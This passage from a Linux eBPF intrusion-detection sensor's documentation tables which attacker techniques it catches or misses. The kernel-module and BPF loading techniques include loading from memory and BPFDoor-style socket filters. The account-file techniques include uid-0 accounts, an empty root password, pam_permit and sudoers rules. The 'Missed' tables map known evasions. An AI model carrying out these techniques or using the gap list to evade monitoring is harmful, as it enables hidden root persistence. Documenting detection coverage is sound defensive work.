| Builds or brings a module and loads it with `insmod` from a temporary directory | Alert, `high` | [`insmod-from-tmp`](../test/corpus/loads/insmod-from-tmp.sh) |
| Loads it with no tool at all: an interpreter makes the system call | Alert, the same. No loader is named, so there is none to avoid | [`python-init-module`](../test/corpus/loads/python-init-module.sh), [`memfd-finit-module`](../test/corpus/loads/memfd-finit-module.sh) |
| Never writes the module down: hands it to the kernel from memory with `init_module` | Alert, `medium` | [`python-init-module`](../test/corpus/loads/python-init-module.sh) |
| Puts it in an anonymous file of `memfd_create` and has the kernel read that | Alert, `high` | [`memfd-finit-module`](../test/corpus/loads/memfd-finit-module.sh) |
| Opens the file, removes it, and loads it through the descriptor | Alert, `high` | [`load-removed-file`](../test/corpus/loads/load-removed-file.sh) |
| Makes a tree named `modules/` and the release of the kernel under a directory of their own, and has the module say that it was built with the kernel | Alert, `high`. Every directory up to the root is looked at, and one of them is not of root | [`copy-the-modules-tree`](../test/corpus/loads/copy-the-modules-tree.sh) |
| Leaves the module in a tree of root, in a file that is their own | Alert, `high` | `TestAModuleIsReportedWithWhereItCameFrom`, `a file of another user`, and `TestWhichModulesAreAFinding` |
| Puts a module that says it is the kernel's own in a directory of root that is not that of the modules | Alert, `high` | `TestAForeignModuleRaisesAnAlertByWhereItCameFrom` |
| Loads a BPF program for the functions of the kernel, a tracepoint, a security hook, a network device or the traffic control | Alert, `medium` | [`python-bpf-kprobe`](../test/corpus/loads/python-bpf-kprobe.sh), [`python-bpf-xdp`](../test/corpus/loads/python-bpf-xdp.sh), `TestAKernelProgramRaisesAnAlertByWhatItCanSee` |
| Uses no BPF tool and no library: the bare system call from an interpreter | Alert, the same | [`python-bpf-kprobe`](../test/corpus/loads/python-bpf-kprobe.sh) |
| Runs a loader of their own, in a file that is not of root | Alert, `high` | [`bpf-by-a-program-of-a-user`](../test/corpus/loads/bpf-by-a-program-of-a-user.sh) |
| Does any of it while the sensor runs with `-block` | Alert, the same. Nothing is refused | `TestASensorThatRefusesLetsKernelCodeIn` |

### Missed

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Has the module say that it was built with the kernel, and puts it in a file of root under the tree of the modules of the running kernel, on a kernel that verifies no signatures | **No alert.** The mark is what the module says about itself, and root can write there. It is what `modprobe` does all day | [`kernel-module`](../test/corpus/loads/kernel-module.sh), which is the benign case and the same thing |
| Puts the module in that tree without the forged mark | Alert, and only `low`: it passes for a driver that was built on the machine | [`dkms-module`](../test/corpus/loads/dkms-module.sh) |
| Uses a classic filter on a socket that receives every packet, as BPFDoor does | **No alert.** A classic filter is given with `setsockopt` and is not loaded as a program | [`classic-socket-filter`](../test/corpus/loads/classic-socket-filter.sh), `TestABPFProgramIsReportedOnceTheKernelTakesIt`, `bpf-classic` |
| Loads a program of the type for one socket and gives it to a socket that receives every packet | **No alert.** The type is one that sees only its own. Where a program is attached is not looked at | [`sniff-with-a-socket-filter`](../test/corpus/loads/sniff-with-a-socket-filter.sh) |
| Loads a program for a control group and attaches it to the root group, which every process is in | **No alert**, for the same reason | not measured |
| Loads the BPF program from an interpreter of the system, and not from a file of their own | Alert, and only `medium`: the interpreter is a program of root | [`python-bpf-kprobe`](../test/corpus/loads/python-bpf-kprobe.sh) |
| Has a tool that is named by an exception load the program | **No alert.** An exception covers everything that the tool loads in that place | `TestAnExceptionForTheLoaderSilencesKernelCode` |
| Signs the module with a key that the kernel trusts | **No alert** is expected. The kernels of the lab verify no signatures, so this path never ran | not measured |
| Loaded the module or the program before the sensor started, or keeps a program pinned and attaches it later | **No alert.** Only a load is looked at | not measured |
| Writes the code into kernel memory through a bug, with no load | **No alert** from these two | not measured |

## The files of the accounts

The eleventh detection looks at a change to `/etc/passwd`, `/etc/shadow`, `/etc/group`, `/etc/gshadow`, `/etc/sudoers`, the files of `/etc/sudoers.d` and `/etc/doas.conf` ([ADR 0028](adr/0028-the-files-of-the-accounts-change-the-way-a-system-changes-them.md)). It asks who changed the file and how: the tools of a system are root, run a program of root, give the name to a new file and never write into the old one, and hold the lock of the accounts. No program is named, and the file is never read. Whoever does any of this is root already. The scripts are [the edits](accounts.md), and the kernel tests are in [`accounts_kernel_test.go`](../internal/adapters/ebpfsource/accounts_kernel_test.go).

### Caught

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Adds an account with user id 0 at the end of `/etc/passwd` with `echo` | Alert, `medium` | [`append-root-account`](../test/corpus/accounts/append-root-account.sh) |
| Uses no shell: an interpreter opens the file and appends | Alert, the same. No program is named, so there is none to avoid | [`python-append-account`](../test/corpus/accounts/python-append-account.sh) |
| Changes a user id to 0, empties the password of root, or adds a user to `wheel`, with `sed -i` | Alert, `medium`: the name went to a new file, and no lock was taken | [`sed-in-place`](../test/corpus/accounts/sed-in-place.sh), [`empty-root-password`](../test/corpus/accounts/empty-root-password.sh), [`group-append-wheel`](../test/corpus/accounts/group-append-wheel.sh) |
| Changes a copy somewhere else and moves it over the file, so that a watch on the old inode sees nothing | Alert, `medium`. The file is found by its name in its directory, after any number of replacements | [`rename-over-shadow`](../test/corpus/accounts/rename-over-shadow.sh), `TestTheSameChangeAgainIsReportedAgain` |
| Swaps the file with another one with `RENAME_EXCHANGE` | Reported, as two renames | `TestAChangeToAFileOfEtcIsReportedHoweverItIsMade`, `exchange of group` |
| Gives the file a second name in another directory and writes under that name | Alert, `medium`, for the name. The write under it is not seen | [`hard-link-then-write`](../test/corpus/accounts/hard-link-then-write.sh) |
| Gives it a second name next to it, in `/etc`, and writes under that | Alert, `medium`, for the name and for the write | `TestAChangeToTheAccountsRaisesAnAlertByHowItWasMade`, `passwd is written under that other name` |
| Calls that second name `shadow.lock`, so that it passes for a lock | Alert, `medium`. A name is a lock only when it is not a name of a file of the list | `TestANameThatLooksLikeALockIsNotOneWhenItIsOfAFileOfTheAccounts` |
| Reaches the file through `/proc/self/root`, through another mount of the directory or through a symbolic link to it | Alert, the same | [`proc-root-path`](../test/corpus/accounts/proc-root-path.sh), `TestAFileOfEtcIsFoundByWhereItIsWhateverPathLedThere` |
| Does it from a process whose root directory is another one, as a container that was given the `/etc` of the host | Reported, with the same path | `TestAFileOfEtcIsFoundByWhereItIsWhateverPathLedThere`; `high` for a container in `TestAChangeFromAContainerIsHigh` |
| Overwrites a line where it is, so that the length of the file does not change | Alert, `medium` | [`dd-in-place`](../test/corpus/accounts/dd-in-place.sh) |
| Maps the file and writes to memory, with no write system call | Alert, `medium`, when it is mapped | [`python-mmap-write`](../test/corpus/accounts/python-mmap-write.sh), `mmap of gshadow` |
| Writes through `io_uring`, with `pwrite`, or has the kernel copy into the file with `copy_file_range` | Reported as written, when the file is closed | `TestAChangeToAFileOfEtcIsReportedHoweverItIsMade` |
| Cuts the file: `truncate` by path, `ftruncate`, or `O_TRUNC` in the open | Alert, `medium` | [`truncate-shadow`](../test/corpus/accounts/truncate-shadow.sh), `truncate of passwd`, `ftruncate of sudoers`, `open-truncate of passwd` |
| Adds a rule at the end of `/etc/sudoers`, or of a file that was already in `sudoers.d` | Alert, `medium` | [`sudoers-append`](../test/corpus/accounts/sudoers-append.sh), [`sudoers-drop-in-append`](../test/corpus/accounts/sudoers-drop-in-append.sh) |
| Makes `/etc/doas.conf` a symbolic link to a file of their own | Alert, `medium` | [`doas-symlink`](../test/corpus/accounts/doas-symlink.sh) |
| Does any of it from a shell on a connection | Alert. It joins the incident of the shell, and says that it came through a connection | [`shell-on-a-connection`](../test/corpus/accounts/shell-on-a-connection.sh), `TestAChangeToTheAccountsOnAConnectionJoinsItsIncident` |
| Does everything as the tools do, lock and all, from a shell on a connection or below one | Alert, in the incident of the shell | `TestAChangeToTheAccountsOnAConnectionJoinsItsIncident`, `TestAChangeUnderTheLockByAProcessOfAnIncidentJoinsIt` |
| Takes the lock and renames, with a program that is a file of an ordinary user | Alert, `high` | `TestAChangeToTheAccountsRaisesAnAlertByHowItWasMade`, `a new passwd under the lock, by a program that is not only root's` |
| Writes to a file of the accounts as an ordinary user, on a machine where its mode was left open | Alert, `high` | the same test, `passwd is written by an ordinary user that it was opened to` |
| Does any of it while the sensor runs with `-block` | Alert, the same. Nothing is refused | `TestASensorThatRefusesLetsTheAccountsBeChanged` |

### Missed

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Is root at a terminal and adds the account with the tool of the system: `useradd -o -u 0` | **No alert.** It is what an administrator does. The sensor knows who changed the file and how, and does not read what it says | [`useradd-second-root`](../test/corpus/accounts/useradd-second-root.sh) |
| Writes a program that takes the lock of the accounts and gives the name to a new file, and runs it as root from a file of root | **No alert**, for the same reason | `TestAChangeToTheAccountsRaisesAnAlertByHowItWasMade`, `a new passwd is given the name, under the lock of the accounts` |
| Writes the rule for `sudo` somewhere else and moves it into `sudoers.d`, or makes a new file there | Alert, and only `low`: it is what `visudo` and a package do | [`sudoers-drop-in-by-rename`](../test/corpus/accounts/sudoers-drop-in-by-rename.sh), [`sudoers-drop-in`](../test/corpus/accounts/sudoers-drop-in.sh) |
| Adds a key to the `authorized_keys` of root | **No alert.** The file is not on the list | [`root-authorized-key`](../test/corpus/accounts/root-authorized-key.sh) |
| Puts `pam_permit` at the top of a file of `/etc/pam.d` | **No alert.** The directory is not looked at | [`pam-permit`](../test/corpus/accounts/pam-permit.sh) |
| Opens the file to read and write, writes without changing its length, and puts the time of the file back | **No alert.** Such a write is found by the time and the length of the file when it is closed | `TestAWriteThatPutsTheTimeBackIsMissed` |
| Opens the file to read and write, writes, and never closes it | **No alert** until the process ends or closes the file | `TestAFileThatIsHeldOpenIsReportedWhenItIsClosed` |
| Gave the file a name in another directory, or opened it for writing, before the sensor started | **No alert.** Only what happens while the sensor watches is followed | not measured |
| Has a tool that is named by an exception make the change | **No alert.** An exception covers everything that the program changes in that place | `TestAnExceptionForTheProgramSilencesAChangeToTheAccounts` |
| Changes a file of `sudoers.d` under a name that `sudo` does not read, and renames it later | No alert for the first, and `low` for the rename | `TestAChangeToTheAccountsRaisesAnAlertByHowItWasMade`, `a file that sudo does not read is made in sudoers.d`, and `TestWhichChangesToTheAccountsAreAFinding` |
| Changes the accounts on a machine whose `/etc` is a mount of its own, or from a sensor that cannot see the first process of the machine | **No alert** is expected: the directory is not recognised | not measured |
| Changes the disk from another system, or the image that the machine is built from | **No alert.** Nothing happens on the machine that is watched | not measured |

## Not an evasion, but worth knowing

- **A program whose file is removed the instant it starts is reported, and one whose file is removed a moment later is not.** An installer that unpacks a helper, starts it and deletes it gets a `medium` alert from the eighth detection, or none, depending on which of the two came first. Both answers are true of the instant the kernel was asked.

- **A crash handler that is installed while the sensor runs is an unexpected one.** The settings are read once. Start the sensor again after changing `core_pattern` or `modprobe`, or the next crash raises an alert.

- **The alert can name a copy of the shell that started the program.** Some shells, dash among them, carry out `program <&3 >&3` by putting the connection on their own descriptors and then creating the process. For an instant the new process is a copy of the shell that holds the connection, and that is what the alert is about: it says `sh`, and `critical`, a moment before the process becomes the program. Nothing is missed, but the severity is one level higher than the program alone would get, and an [exception](exceptions.md) for the program does not cover that copy.
- **A script is judged by its interpreter.** The path that was executed is the script, and the kernel names the process after it. The file that runs is the interpreter, and that is the name that counts: a shell script started on a connection is a shell on a connection, and `critical`.

## Not measured yet

- A relay that encrypts, with a listener that speaks TLS in the lab. Nothing the second detection reads depends on what goes through the relay.
- A connection made through `io_uring`. Nothing the detection reads depends on how the socket was connected, but no script tries it yet.
- SCTP. It is a socket of the internet families and is treated as one; the lab has no technique for it.
- An attacker who is root and turns on the sensor itself: unloading its programs or killing it. Nothing here prevents that.
